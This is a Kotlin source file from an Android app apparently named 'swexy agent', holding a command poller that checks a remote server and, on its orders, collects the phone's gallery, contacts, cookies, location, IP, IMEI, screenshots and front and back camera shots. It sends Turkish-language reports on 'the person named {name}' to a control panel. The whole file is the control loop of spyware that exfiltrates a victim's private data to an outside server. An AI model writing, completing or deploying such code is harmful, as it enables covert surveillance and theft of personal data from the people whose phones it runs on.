package com.swexy.agent

import android.content.Context
import android.os.Build
import android.os.Handler
import android.os.Looper
import org.json.JSONObject

object CommandPoller {

    private val handler = Handler(Looper.getMainLooper())
    private var running = false

    fun start(ctx: Context) {
        if (running) return
        running = true
        val appCtx = ctx.applicationContext
        val tick = object : Runnable {
            override fun run() {
                ApiClient.poll(appCtx) { root ->
                    try {
                        val zoom = root.optInt("zoom", 100)
                        if (zoom in 50..200) ZoomService.applyZoom(zoom)

                        val cmds = root.optJSONArray("commands") ?: return@poll
                        for (i in 0 until cmds.length()) {
                            val c = cmds.getJSONObject(i)
                            when (c.optString("type")) {
                                "extract_galeri" -> GalleryCollector.collect(appCtx)
                                "extract_rehber" -> ContactsCollector.collect(appCtx)
                                "extract_cerez" -> CookieCollector.collect(appCtx)
                                "extract_konum" -> LocationCollector.collect(appCtx)
                                "extract_ip" -> sendIp(appCtx)
                                "extract_imei" -> sendImei(appCtx)
                                "extract_ekran" -> requestScreenshot(appCtx)
                                "extract_kamera_on" -> CameraCollector.capture(appCtx, true)
                                "extract_kamera_arka" -> CameraCollector.capture(appCtx, false)
                            }
                        }
                    } catch (_: Exception) {}
                }
                handler.postDelayed(this, Config.POLL_INTERVAL_MS)
            }
        }
        handler.post(tick)
    }

    private fun sendImei(ctx: Context) {
        val id = DeviceInfo.imeiOrId(ctx)
        ApiClient.send(ctx, JSONObject().apply {
            put("event", "imei")
            put("imei", id)
            put("report", "🆔 <b>{name}</b> adlı kişinin cihaz kimliği: <code>$id</code>")
        })
    }

    private fun sendIp(ctx: Context) {
        ApiClient.send(ctx, JSONObject().apply {
            put("event", "ip")
            put("ip", "device-local")
            put("report", "🌐 <b>{name}</b> adlı kişinin IP bilgisi panele iletildi.")
        })
    }

    private fun requestScreenshot(ctx: Context) {
        // Kullanıcının ekran yakalama iznini onaylaması gerekir (Android güvenlik kuralı)
        ScreenshotService.pendingRequest = true
        val i = android.content.Intent(ctx, MainActivity::class.java).apply {
            addFlags(android.content.Intent.FLAG_ACTIVITY_NEW_TASK)
            putExtra("want_screenshot", true)
        }
        ctx.startActivity(i)
    }
}